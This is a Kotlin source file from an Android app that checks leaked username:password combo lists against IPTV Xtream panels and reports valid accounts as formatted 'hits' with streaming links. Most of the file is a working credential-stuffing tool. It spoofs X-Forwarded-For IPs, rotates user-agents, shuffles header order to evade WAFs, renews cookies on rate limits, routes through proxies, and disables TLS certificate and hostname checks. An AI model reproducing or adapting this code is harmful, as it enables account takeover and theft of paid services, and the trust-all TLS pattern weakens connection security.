package com.ascan.ascanagent.data

import okhttp3.Cookie
import okhttp3.CookieJar
import okhttp3.HttpUrl
import okhttp3.OkHttpClient
import okhttp3.Request
import org.json.JSONObject
import java.security.SecureRandom
import java.security.cert.X509Certificate
import java.util.Collections
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.TimeUnit
import javax.net.ssl.SSLContext
import javax.net.ssl.TrustManager
import javax.net.ssl.X509TrustManager
import kotlin.math.min
import kotlin.random.Random

object XtreamApi {

    // ------------------------------------------------------------------
    // Bypass de verdade (portado da versao Python: get_headers_avancados,
    // get_session_hibrida, fetch_json_hibrido). O modo Bypass nativo era
    // so um rotulo; agora as requisicoes carregam cabecalhos de navegador,
    // IP aleatorio em X-Forwarded-For e sessoes com cookies renovaveis.
    // ------------------------------------------------------------------

    private val browserUas = listOf(
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:132.0) Gecko/20100101 Firefox/132.0",
        "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Web0S; Linux/SmartTV) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/79.0.3945.79 Safari/537.36 WebAppManager",
        "Mozilla/5.0 (PlayStation 5; 6.50) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Safari/605.1.15",
        "Mozilla/5.0 (Linux; Android 11; BRAVIA 4K UR3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/99.0.4844.88 Safari/537.36"
    )

    private val playerUas = listOf(
        "TiviMate/4.7.0 (Android 11; NVIDIA SHIELD TV Pro)",
        "TiviMate/5.1.0 (Android 13)",
        "TiviMate/5.0.2 (Linux; Android 12)",
        "IPTVSmartersPro/3.1.5 (Linux; Android 9) ExoPlayerLib/2.11.8",
        "IPTV Smarters Pro",
        "IPTV Smarters Player",
        "OTT Navigator/1.7.2.2",
        "OTT Navigator/1.6.9.4 (Android)",
        "VLC/3.0.18 LibVLC/3.0.18",
        "VLC/3.0.20 LibVLC/3.0.20",
        "GSE SMART IPTV/7.7",
        "XCIPTV/1.0",
        "IBO Player",
        "Duplex IPTV",
        "SS IPTV"
    )

    private val allUas = browserUas + playerUas

    private val acceptLangs = listOf(
        "pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7",
        "en-US,en;q=0.9",
        "pt-BR,pt;q=0.9",
        "es-ES,es;q=0.9"
    )

    private val referers = listOf(
        "https://www.google.com/",
        "https://www.bing.com/",
        "https://www.duckduckgo.com/",
        "https://www.youtube.com/",
        "https://www.facebook.com/",
        "https://www.reddit.com/",
        "https://www.wikipedia.org/",
        ""
    )

    /** User-Agent ALEATORIO (nao round-robin) — e sem nenhum UA okhttp na lista. */
    fun nextUa(): String = allUas[Random.nextInt(allUas.size)]

    private fun randomIp(): String =
        (1..4).joinToString(".") { Random.nextInt(1, 255).toString() }

    /**
     * Cabecalhos avancados estilo navegador (Python: get_headers_avancados).
     * Nao define Accept-Encoding manualmente: o OkHttp so descomprime
     * gzip quando ele mesmo adiciona o cabecalho.
     */
    fun advancedHeaders(ua: String): Map<String, String> {
        val isBrowser = ua.contains("Chrome") || ua.contains("Firefox") || ua.contains("Safari")
        val h = LinkedHashMap<String, String>()
        h["User-Agent"] = ua
        h["Accept"] = if (isBrowser) {
            "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7"
        } else {
            "application/json, text/plain, */*"
        }
        h["Accept-Language"] = acceptLangs.random()
        h["Connection"] = "keep-alive"
        h["Cache-Control"] = "no-cache"
        h["Pragma"] = "no-cache"
        if (isBrowser) {
            h["Sec-Fetch-Site"] = "none"
            h["Sec-Fetch-Mode"] = "navigate"
            h["Sec-Fetch-User"] = "?1"
            h["Sec-Fetch-Dest"] = "document"
            if (ua.contains("Chrome")) {
                h["Sec-Ch-Ua"] =
                    "\"Google Chrome\";v=\"131\", \"Chromium\";v=\"131\", \"Not_A Brand\";v=\"24\""
                h["Sec-Ch-Ua-Mobile"] = if (ua.contains("Mobile")) "?1" else "?0"
                h["Sec-Ch-Ua-Platform"] = "\"Windows\""
            }
            h["Viewport-Width"] = Random.nextInt(800, 1921).toString()
            h["Device-Memory"] = listOf("4", "8", "16").random()
            h["RTT"] = Random.nextInt(50, 201).toString()
            h["Downlink"] = Random.nextInt(5, 16).toString()
            h["ECT"] = listOf("4g", "3g").random()
            h["DNT"] = listOf("1", "0").random()
            h["Upgrade-Insecure-Requests"] = "1"
        }
        val ip = randomIp()
        h["X-Forwarded-For"] = ip
        h["X-Real-IP"] = ip
        h["X-Originating-IP"] = ip
        h["Client-IP"] = ip
        if (Random.nextFloat() > 0.3f) {
            val ref = referers.random()
            if (ref.isNotBlank()) h["Referer"] = ref
        }
        return h
    }

    // ------------------------------------------------------------------
    // Sessao com cookies (substituto do cloudscraper no Android: nao ha
    // cloudscraper p/ Kotlin; cookies persistentes + renovacao em 403/429
    // resolvem parte dos desafios que dependem de cookie).
    // ------------------------------------------------------------------

    private val cookieStore = ConcurrentHashMap<String, MutableList<Cookie>>()

    private val cookieJar = object : CookieJar {
        override fun saveFromResponse(url: HttpUrl, cookies: List<Cookie>) {
            val list = cookieStore.getOrPut(url.host) {
                Collections.synchronizedList(mutableListOf())
            }
            synchronized(list) {
                for (c in cookies) {
                    list.removeAll { it.name == c.name }
                    list.add(c)
                }
            }
        }

        override fun loadForRequest(url: HttpUrl): List<Cookie> {
            val list = cookieStore[url.host] ?: return emptyList()
            val now = System.currentTimeMillis()
            synchronized(list) {
                list.removeAll { it.expiresAt < now }
                return list.filter { it.matches(url) }.toList()
            }
        }
    }

    /** Renova a sessao de um host (limpa cookies) — como renew_session_hibrida. */
    fun renewSessionFor(host: String) {
        cookieStore.remove(host.substringBefore(":"))
    }

    private val trustAll = object : X509TrustManager {
        override fun checkClientTrusted(chain: Array<X509Certificate>, authType: String) {}
        override fun checkServerTrusted(chain: Array<X509Certificate>, authType: String) {}
        override fun getAcceptedIssuers(): Array<X509Certificate> = arrayOf()
    }

    private val client: OkHttpClient by lazy {
        val ssl = SSLContext.getInstance("TLS")
        ssl.init(null, arrayOf<TrustManager>(trustAll), SecureRandom())
        OkHttpClient.Builder()
            .sslSocketFactory(ssl.socketFactory, trustAll)
            .hostnameVerifier { _, _ -> true }
            .cookieJar(cookieJar)
            .connectTimeout(8, TimeUnit.SECONDS)
            .readTimeout(8, TimeUnit.SECONDS)
            .writeTimeout(8, TimeUnit.SECONDS)
            .followRedirects(true)
            .build()
    }

    fun normServer(raw: String): String {
        var s = raw.trim()
        listOf("https://", "http://", "HTTP://", "HTTPS://").forEach {
            if (s.startsWith(it)) s = s.removePrefix(it)
        }
        return s.trimEnd('/')
    }

    data class CheckResult(
        val hit: Boolean,
        val code: Int,
        val err: String,
        val data: JSONObject?,
        /** "cloudflare" | "waf" | "rate_limit" | "" */
        val block: String = "",
        val scheme: String = "http"
    )

    data class ServerFullInfo(
        val live: Int,
        val series: Int,
        val vod: Int,
        val timezone: String,
        val protocol: String,
        val rtmpPort: String,
        val httpsPort: String,
        val timeNow: String
    )

    /** Detecta o tipo de bloqueio pelo corpo da resposta (p/ log e ranking). */
    fun detectBlock(body: String, code: Int): String {
        if (code == 429) return "rate_limit"
        val b = body.lowercase()
        return when {
            "cloudflare" in b || "cf-ray" in b || "attention required" in b ||
                "checking your browser" in b || "cf-chl" in b || "turnstile" in b ||
                "just a moment" in b -> "cloudflare"
            code == 403 -> "waf"
            else -> ""
        }
    }

    fun fetchFullInfo(server: String, user: String, pass: String, timeoutSec: Long = 12, preferredScheme: String? = null): ServerFullInfo? {
        val host = normServer(server)
        // Esquema que ja funcionou primeiro; sem ele, http (painel
        // Xtream http-only pendura no https ate o timeout).
        val schemes = when (preferredScheme?.lowercase()) {
            "https" -> listOf("https", "http")
            else -> listOf("http", "https")
        }
        for (scheme in schemes) {
            val base = "$scheme://$host/player_api.php?username=${enc(user)}&password=${enc(pass)}"
            val info = try {
                val c = buildClient(timeoutSec * 1000, null)
                val apiReq = Request.Builder().url(base).applyHeaders(nextUa()).get().build()
                val apiBody = c.newCall(apiReq).execute().use { resp ->
                    if (!resp.isSuccessful) return@use null
                    readLimited(resp, 65536).ifBlank { null }
                } ?: continue
                val json = JSONObject(apiBody)
                val si = json.optJSONObject("server_info")
                val tz = si?.optString("timezone", "-") ?: "-"
                val proto = si?.optString("server_protocol", scheme) ?: scheme
                val rtmp = si?.optString("rtmp_port", "-") ?: "-"
                val httpsP = si?.optString("https_port", "-") ?: "-"
                val tnow = si?.optString("time_now", "-") ?: "-"

                fun countAction(action: String): Int {
                    // Conta em streaming (sem baixar/parsear o JSON inteiro:
                    // lista de canais pode ter dezenas de MB).
                    return try {
                        val u = "$base&action=$action"
                        val req = Request.Builder().url(u).applyHeaders(nextUa()).get().build()
                        c.newCall(req).execute().use { resp ->
                            val input = resp.body?.byteStream() ?: return 0
                            val needle = if (action == "get_series") "\"series_id\"" else "\"stream_id\""
                            val buf = ByteArray(65536)
                            var carry = ""
                            var count = 0
                            while (true) {
                                val n = input.read(buf)
                                if (n <= 0) break
                                val chunk = carry + String(buf, 0, n, Charsets.UTF_8)
                                var idx = chunk.indexOf(needle)
                                while (idx >= 0) {
                                    count++
                                    idx = chunk.indexOf(needle, idx + needle.length)
                                }
                                carry = chunk.takeLast(needle.length)
                            }
                            count
                        }
                    } catch (_: Exception) { 0 }
                }

                ServerFullInfo(
                    live = countAction("get_live_streams"),
                    series = countAction("get_series"),
                    vod = countAction("get_vod_streams"),
                    timezone = tz,
                    protocol = proto,
                    rtmpPort = rtmp,
                    httpsPort = httpsP,
                    timeNow = tnow
                )
            } catch (_: Exception) {
                null
            }
            if (info != null) return info
        }
        return null
    }

    /** Le no maximo [max] bytes do corpo (nunca o corpo inteiro: get.php/
     *  xmltv.php podem devolver MBs e travar o teste/memoria). */
    private fun readLimited(resp: okhttp3.Response, max: Int = 8192): String {
        val body = resp.body ?: return ""
        return try {
            val buf = ByteArray(max)
            var total = 0
            val input = body.byteStream()
            while (total < max) {
                val n = input.read(buf, total, max - total)
                if (n <= 0) break
                total += n
            }
            String(buf, 0, total, Charsets.UTF_8)
        } catch (_: Exception) { "" }
    }

    /**
     * Testa o servidor RAPIDO, com teto total de tempo (~12s no pior caso).
     *
     * Antes: login via check() (ate 7 endpoints x https+http) + varredura
     * de 8 URLs, cada uma com connect+read de 6s e corpo lido inteiro —
     * servidor http-only ficava minutos girando sem resultado.
     *
     * Agora: respeita o esquema digitado (http:// testa http primeiro),
     * 1 login real por esquema (sem fallbacks de scan), para na primeira
     * resposta definitiva, le so 8KB e cada chamada tem callTimeout com
     * o tempo que resta do teto.
     */
    fun probeServer(server: String, timeoutSec: Long = 6, cred: Credential? = null): ProbeResult {
        val raw = server.trim()
        val host = normServer(raw)
        if (host.isBlank()) return ProbeResult(host, "OFF", "vazio")
        val typedScheme = when {
            raw.startsWith("http://", true) -> "http"
            raw.startsWith("https://", true) -> "https"
            else -> null
        }
        // Digitou o esquema: ele primeiro; o outro so se nao houver
        // resposta nenhuma. Sem esquema: http primeiro (painel Xtream
        // quase sempre e http; https em host http-only pendura).
        val schemes = when (typedScheme) {
            "http" -> listOf("http", "https")
            "https" -> listOf("https", "http")
            else -> listOf("http", "https")
        }
        val deadline = System.currentTimeMillis() + 12_000
        fun remainingMs(): Long = deadline - System.currentTimeMillis()
        var sawTimeout = false
        var sawDns = false
        var lastDetail = ""

        for (scheme in schemes) {
            if (remainingMs() < 1500) break
            // 1 chamada so por esquema: login real se houver credencial,
            // senao player_api pelado (responde user_info/server_info).
            val url = if (cred != null)
                "$scheme://$host/player_api.php?username=${enc(cred.user)}&password=${enc(cred.pass)}"
            else "$scheme://$host/player_api.php"
            val perCall = minOf(timeoutSec * 1000, remainingMs()).coerceAtLeast(1000)
            val c = buildClient(perCall, null)
            try {
                val req = Request.Builder().url(url).applyHeaders(nextUa()).get().build()
                c.newCall(req).execute().use { resp ->
                    val code = resp.code
                    val body = readLimited(resp)
                    val looksXtream = body.contains("user_info", true) ||
                        body.contains("server_info", true) ||
                        body.contains("#EXTM3U", true)
                    when {
                        code == 200 && looksXtream -> {
                            val authOk = body.contains("\"auth\":1") ||
                                body.contains("\"auth\": 1") ||
                                body.contains("\"status\":\"Active\"", true) ||
                                body.contains("\"status\": \"Active\"", true)
                            return ProbeResult(host, "ONLINE",
                                if (authOk) "login OK ($scheme)" else "Xtream ($scheme)")
                        }
                        code in listOf(403, 401, 429) -> {
                            val kind = detectBlock(body, code)
                            return ProbeResult(host, "PROT",
                                (if (kind.isNotBlank()) "$kind $code" else "bloqueio $code") + " ($scheme)")
                        }
                        code != 0 -> {
                            // Servidor respondeu: vivo, mas nao provou Xtream.
                            // Nao adianta tentar o outro esquema nem mais paths.
                            return ProbeResult(host, "HTTP", "HTTP $code ($scheme)")
                        }
                        else -> {}
                    }
                }
            } catch (_: java.net.UnknownHostException) {
                sawDns = true
                lastDetail = "DNS nao resolve"
                break // DNS nao muda com o esquema
            } catch (e: Exception) {
                if (e is java.net.SocketTimeoutException ||
                    e.javaClass.simpleName.contains("Timeout", true) ||
                    e.message?.contains("timeout", true) == true
                ) {
                    sawTimeout = true
                    lastDetail = "sem resposta em ${perCall / 1000}s ($scheme)"
                } else {
                    lastDetail = "${e.javaClass.simpleName} ($scheme)"
                }
                // sem resposta neste esquema: tenta o outro se sobrar tempo
            }
        }
        return when {
            sawDns -> ProbeResult(host, "OFF", lastDetail.ifBlank { "DNS" })
            sawTimeout -> ProbeResult(host, "TIMEOUT", lastDetail.ifBlank { "sem resposta" })
            else -> ProbeResult(host, "OFF", lastDetail.ifBlank { "sem conexao" })
        }
    }

    fun testProxy(proxyUrl: String, timeoutMs: Long = 1500): Boolean {
        return try {
            val c = buildClient(timeoutMs, proxyUrl)
            // generate_204: endpoint estavel e leve (o httpbin caia e matava
            // todos os proxies no teste).
            val req = Request.Builder()
                .url("https://www.google.com/generate_204")
                .header("User-Agent", "AScanAgent/${AppConfig.VERSION}")
                .get()
                .build()
            c.newCall(req).execute().use { resp ->
                resp.code == 204 || resp.isSuccessful
            }
        } catch (_: Exception) {
            false
        }
    }

    fun check(
        server: String,
        user: String,
        pass: String,
        timeoutSec: Long = 5,
        proxyUrl: String? = null,
        retries: Int = 2,
        jitterMs: Long = 200
    ): CheckResult {
        val host = normServer(server)
        // HTTPS primeiro; HTTP so se nao houver resposta nenhuma (code 0).
        for (scheme in listOf("https", "http")) {
            val result = checkWithScheme(
                scheme, host, user, pass, timeoutSec, proxyUrl, retries, jitterMs
            )
            if (result.hit || result.code != 0) return result
        }
        return CheckResult(false, 0, "none", null)
    }

    private fun checkWithScheme(
        scheme: String,
        host: String,
        user: String,
        pass: String,
        timeoutSec: Long,
        proxyUrl: String?,
        retries: Int,
        jitterMs: Long
    ): CheckResult {
        val apiUrl = "$scheme://$host/player_api.php?username=${enc(user)}&password=${enc(pass)}"
        val userInfoUrl = "$scheme://$host/player_api.php?action=get_user_info&username=${enc(user)}&password=${enc(pass)}"
        val m3uUrl = "$scheme://$host/get.php?username=${enc(user)}&password=${enc(pass)}&type=m3u_plus&output=ts"
        val m3uHls = "$scheme://$host/get.php?username=${enc(user)}&password=${enc(pass)}&type=m3u_plus&output=hls"
        val m3uPlain = "$scheme://$host/get.php?username=${enc(user)}&password=${enc(pass)}&type=m3u"
        val panelUrl = "$scheme://$host/panel_api.php?username=${enc(user)}&password=${enc(pass)}"
        val portalUrl = "$scheme://$host/portal.php?username=${enc(user)}&password=${enc(pass)}"
        val c = buildClient(timeoutSec * 1000, proxyUrl)
        // Teto por credencial/esquema: sem isto, retries + 6 fallbacks
        // prendiam a thread por ~1min numa credencial morta.
        val deadlineMs = System.currentTimeMillis() + timeoutSec * 1000 * 4
        fun timeLeft() = System.currentTimeMillis() < deadlineMs

        val attempts = retries.coerceIn(1, 4)
        var last = CheckResult(false, 0, "none", null, scheme = scheme)
        for (attempt in 0 until attempts) {
            last = doRequest(c, apiUrl, nextUa()).copy(scheme = scheme)
            if (last.hit) return last
            if (last.code == 200 && last.err == "inactive") {
                // JSON veio e NEGOU de forma definitiva — tenta M3U mesmo
                // assim (ha paineis que mentem no player_api e servem M3U)
                // e para por ai: get_user_info/panel diriam o mesmo.
                val m3uHit = tryM3u(c, m3uUrl)
                if (m3uHit) return CheckResult(true, 200, "hit_m3u", null, scheme = scheme)
                val hlsHit = tryM3u(c, m3uHls)
                if (hlsHit) return CheckResult(true, 200, "hit_hls", null, scheme = scheme)
                return last
            }
            if (last.code == 200 && last.err == "bad_json") {
                // 200 sem JSON: pagina de WAF ou painel estranho — nao e
                // negacao definitiva; cai p/ os fallbacks abaixo.
                break
            }
            if (last.code == 403 || last.code == 429 || last.code in 500..599) {
                // Renova a sessao (limpa cookies) como o Python faz em
                // 403/429/5xx — 500/502/503/520/521/522 sao "servidor
                // ocupado", nao senha errada.
                renewSessionFor(host)
            }
            if (attempt < attempts - 1 && (
                    last.code in listOf(403, 429, 401, 0, 500, 502, 503, 520, 521, 522) ||
                        last.err.contains("Timeout", true)
                    )
            ) {
                // Backoff exponencial de verdade: 1s -> 2s -> 4s + jitter
                val backoff = (1000L shl min(attempt, 3)) +
                    Random.nextLong(0, jitterMs.coerceAtLeast(1) + 1)
                try { Thread.sleep(min(backoff, 8000L)) } catch (_: Exception) {}
            } else {
                break
            }
        }

        // Timeout puro (host nao respondeu nada): fallback so repete a
        // espera. Devolve ja; a 2a passada do engine re-tenta depois.
        if (last.code == 0 && last.err.contains("Timeout", true)) return last
        if (!timeLeft()) return last
        // Sem negacao definitiva (403/429/5xx/bad_json): tenta os outros
        // caminhos validos do Xtream — paineis diferentes respondem
        // diferente, e um so endpoint perde hits.
        val uiHit = doRequest(c, userInfoUrl, nextUa())
        if (uiHit.hit) return uiHit.copy(scheme = scheme)
        if (!timeLeft()) return last
        val m3uHit = tryM3u(c, m3uUrl)
        if (m3uHit) return CheckResult(true, 200, "hit_m3u", null, scheme = scheme)
        if (!timeLeft()) return last
        val hlsHit = tryM3u(c, m3uHls)
        if (hlsHit) return CheckResult(true, 200, "hit_hls", null, scheme = scheme)
        val plainHit = tryM3u(c, m3uPlain)
        if (plainHit) return CheckResult(true, 200, "hit_m3u", null, scheme = scheme)
        val panelHit = doRequest(c, panelUrl, nextUa())
        if (panelHit.hit) return panelHit.copy(scheme = scheme)
        val portalHit = tryM3u(c, portalUrl)
        if (portalHit) return CheckResult(true, 200, "hit_portal", null, scheme = scheme)
        return last
    }

    private fun tryM3u(c: OkHttpClient, url: String): Boolean {
        return try {
            val req = Request.Builder()
                .url(url)
                .applyHeaders(nextUa())
                .get()
                .build()
            c.newCall(req).execute().use { resp ->
                if (resp.code != 200) return false
                val body = resp.body ?: return false
                // so le os primeiros 8KB para nao estourar memoria com M3U grande
                val buf = ByteArray(8192)
                val n = body.byteStream().read(buf)
                if (n <= 0) return false
                val head = String(buf, 0, n, Charsets.UTF_8)
                head.contains("#EXTM3U", ignoreCase = true) ||
                    head.contains("#EXTINF", ignoreCase = true)
            }
        } catch (_: Exception) {
            false
        }
    }

    private fun doRequest(c: OkHttpClient, url: String, ua: String): CheckResult {
        return try {
            val req = Request.Builder()
                .url(url)
                .applyHeaders(ua)
                .get()
                .build()
            c.newCall(req).execute().use { resp ->
                val code = resp.code
                val body = readLimited(resp, 65536)
                if (code == 200 && body.isNotBlank()) {
                    try {
                        val json = JSONObject(body)
                        val ui = json.optJSONObject("user_info")
                        val st = ui?.optString("status", "")?.lowercase().orEmpty()
                        val auth = ui?.optInt("auth", -1)
                        // "trial" e auth=1 sem status tambem sao conta valida:
                        // paineis diferentes devolvem o ativo de jeitos
                        // diferentes; so e negacao quando o status prova isso.
                        if (st in listOf("active", "1", "true", "ok", "trial") ||
                            (st.isBlank() && auth == 1)
                        ) {
                            CheckResult(true, 200, "hit", json)
                        } else {
                            CheckResult(false, 200, "inactive", json)
                        }
                    } catch (_: Exception) {
                        CheckResult(false, 200, "bad_json", null, block = detectBlock(body, code))
                    }
                } else {
                    CheckResult(false, code, "http_$code", null, block = detectBlock(body, code))
                }
            }
        } catch (e: java.net.SocketTimeoutException) {
            CheckResult(false, 0, "Timeout", null)
        } catch (e: Exception) {
            CheckResult(false, 0, e.javaClass.simpleName, null)
        }
    }

    /** Aplica os cabecalhos avancados num Request.Builder. A ordem dos
     * cabecalhos e embaralhada a cada requisicao: paineis e WAFs que
     * assinam a ordem dos headers nao veem um padrao fixo. */
    private fun Request.Builder.applyHeaders(ua: String): Request.Builder {
        advancedHeaders(ua).entries.shuffled().forEach { (k, v) -> header(k, v) }
        return this
    }

    fun buildHit(
        server: String,
        user: String,
        pass: String,
        data: JSONObject?,
        combo: String,
        nick: String = "",
        scheme: String = "http"
    ): Hit {
        val host = normServer(server)
        val ui = data?.optJSONObject("user_info")
        val si = data?.optJSONObject("server_info")
        val port = if (host.contains(":")) host.substringAfter(":") else (si?.optString("port") ?: "80")
        val hostOnly = host.substringBefore(":")
        val exp = ui?.optString("exp_date", "0") ?: "0"
        val created = ui?.optString("created_at")
            ?: ui?.optString("create_date", "0")
            ?: "0"
        var unlimited = exp in listOf("0", "null", "None", "")
        var daysLeft = ""
        if (!unlimited) {
            try {
                val dias = ((exp.toLong() - System.currentTimeMillis() / 1000) / 86400).toInt()
                if (dias > 3650) unlimited = true
                else daysLeft = "${dias.coerceAtLeast(0)}"
            } catch (_: Exception) {
                unlimited = true
            }
        }
        val plan = when {
            unlimited -> "ILIMITADO"
            ui?.optString("is_trial", "0") in listOf("1", "true", "True") -> "TRIAL"
            else -> "PREMIUM"
        }
        var status = (ui?.optString("status", "Active") ?: "Active").uppercase()
        if (status in listOf("1", "TRUE", "OK", "ACTIVE")) status = "ONLINE"
        val conex = "${ui?.optString("active_cons", "0")}/${ui?.optString("max_connections", "1")}"
        val createdS = fmtTs(created)
        val expS = if (unlimited) "Ilimitado" else fmtTs(exp)
        val m3u =
            "$scheme://$host/get.php?username=${enc(user)}&password=${enc(pass)}&type=m3u_plus&output=ts"
        val epg =
            "$scheme://$host/xmltv.php?username=${enc(user)}&password=${enc(pass)}"
        val comboShow = combo.removeSuffix(".txt").removeSuffix(".TXT").removeSuffix(".csv")
        val head = when (plan) {
            "ILIMITADO" -> "HIT ILIMITADO"
            "TRIAL" -> "HIT TRIAL"
            else -> "HIT ONLINE"
        }
        val nickShow = nick.trim().ifBlank { "-" }
        val text = buildString {
            appendLine("✅ $head")
            appendLine("━━━━━━━━━━━━━━━━━━━━━━━━")
            appendLine("🌐 Server : $scheme://$host")
            appendLine("💻 DNS    : $hostOnly:$port")
            appendLine("────────────────────")
            appendLine("👤 User   : $user")
            appendLine("🔑 Pass   : $pass")
            appendLine("🟢 Status : $status")
            appendLine("📋 Plano  : $plan")
            appendLine("📶 Conex  : $conex")
            appendLine("📅 Criado : $createdS")
            appendLine("⏰ Expira : $expS" + if (daysLeft.isNotBlank()) " · $daysLeft dias" else "")
            appendLine("────────────────────")
            appendLine("📺 M3U:")
            appendLine(m3u)
            appendLine("🗓 EPG:")
            appendLine(epg)
            appendLine("────────────────────")
            appendLine("📁 Combo  : $comboShow")
            appendLine("👤 Scan por: $nickShow")
            appendLine("✈️ Telegram: ${AppConfig.TELEGRAM}")
            appendLine("────────────────────")
            appendLine("AScan Agent ${AppConfig.VERSION}")
        }
        return Hit(
            server = "$hostOnly:$port",
            user = user,
            pass = pass,
            status = status,
            plan = plan,
            connections = conex,
            created = createdS,
            expires = expS,
            daysLeft = daysLeft,
            m3u = m3u,
            epg = epg,
            combo = comboShow,
            unlimited = unlimited,
            text = text,
            nick = nickShow
        )
    }

    private fun fmtTs(v: String): String {
        if (v in listOf("0", "", "null", "None")) return "-"
        return try {
            val ts = v.toLong()
            val sdf = java.text.SimpleDateFormat("dd/MM/yyyy", java.util.Locale.getDefault())
            sdf.format(java.util.Date(ts * 1000))
        } catch (_: Exception) {
            v
        }
    }

    private fun enc(s: String): String =
        java.net.URLEncoder.encode(s, "UTF-8")

    private fun buildClient(timeoutMs: Long, proxyUrl: String?): OkHttpClient {
        val b = client.newBuilder()
            .connectTimeout(timeoutMs, TimeUnit.MILLISECONDS)
            .readTimeout(timeoutMs, TimeUnit.MILLISECONDS)
            // Teto da chamada inteira (connect+TLS+leitura): sem isto,
            // connect 6s + read 6s viravam 12s por requisicao.
            .callTimeout(timeoutMs + 2000, TimeUnit.MILLISECONDS)
        if (!proxyUrl.isNullOrBlank()) {
            try {
                val raw = proxyUrl.trim()
                val isSocks = raw.startsWith("socks5://", true) ||
                    raw.startsWith("socks4://", true) ||
                    raw.startsWith("socks://", true)
                val u = when {
                    "://" in raw -> java.net.URI(raw)
                    else -> java.net.URI("http://$raw")
                }
                val host = u.host ?: return b.build()
                val port = when {
                    u.port > 0 -> u.port
                    isSocks -> 1080
                    else -> 80
                }
                val type = if (isSocks) java.net.Proxy.Type.SOCKS else java.net.Proxy.Type.HTTP
                b.proxy(java.net.Proxy(type, java.net.InetSocketAddress(host, port)))
            } catch (_: Exception) {
            }
        }
        return b.build()
    }

    fun fetchText(url: String, timeoutSec: Long = 20): String? {
        return try {
            val req = Request.Builder().url(url).header("User-Agent", "AScanAgent/${AppConfig.VERSION}").get().build()
            client.newBuilder()
                .connectTimeout(timeoutSec, TimeUnit.SECONDS)
                .readTimeout(timeoutSec, TimeUnit.SECONDS)
                .build()
                .newCall(req).execute().use { r ->
                    if (r.isSuccessful) r.body?.string() else null
                }
        } catch (_: Exception) {
            null
        }
    }

    /**
     * Combos online: agora so pelo servidor licenciado, com o token da
     * licenca (LicenseManager). Sem licenca ativa, lista vazia.
     */
    fun listOnlineCombos(context: android.content.Context): List<Pair<String, String>> =
        LicenseManager.listCombos(context)

    /**
     * Parse de combo corrigido: separa usuario/senha so no PRIMEIRO ':'
     * (senha com ':' nao e truncada) e deduplica as linhas, mantendo a
     * ordem. '|' e ';' continuam valendo como separador.
     */
    fun parseCombo(text: String): List<Credential> =
        parseComboLines(text.lineSequence())

    /**
     * Parse linha a linha (streaming) com teto de credenciais: combo
     * gigante nao estoura a memoria nem trava a tela. Deve rodar fora
     * da thread principal (Dispatchers.IO).
     */
    fun parseComboLines(lines: Sequence<String>): List<Credential> {
        val seen = HashSet<Long>()
        val out = ArrayList<Credential>(4096)
        for (raw in lines) {
            if (out.size >= MAX_COMBO_LINES) break
            val line = raw.trim()
            if (line.isEmpty() || line.startsWith("#")) continue
            val norm = if ('|' in line || ';' in line)
                line.replace('|', ':').replace(';', ':') else line
            val i = norm.indexOf(':')
            if (i <= 0) continue
            val u = norm.substring(0, i).trim()
            val p = norm.substring(i + 1).trim()
            if (u.isEmpty() || p.isEmpty()) continue
            // dedupe por hash (sem guardar outra copia de cada linha)
            var h = 1125899906842597L
            for (c in u) h = h * 31 + c.code
            h = h * 31 + 58
            for (c in p) h = h * 31 + c.code
            if (seen.add(h)) out += Credential(u, p)
        }
        return out
    }

    /** Teto por combo: acima disso o aparelho trava/fecha (memoria). */
    const val MAX_COMBO_LINES = 300_000
}
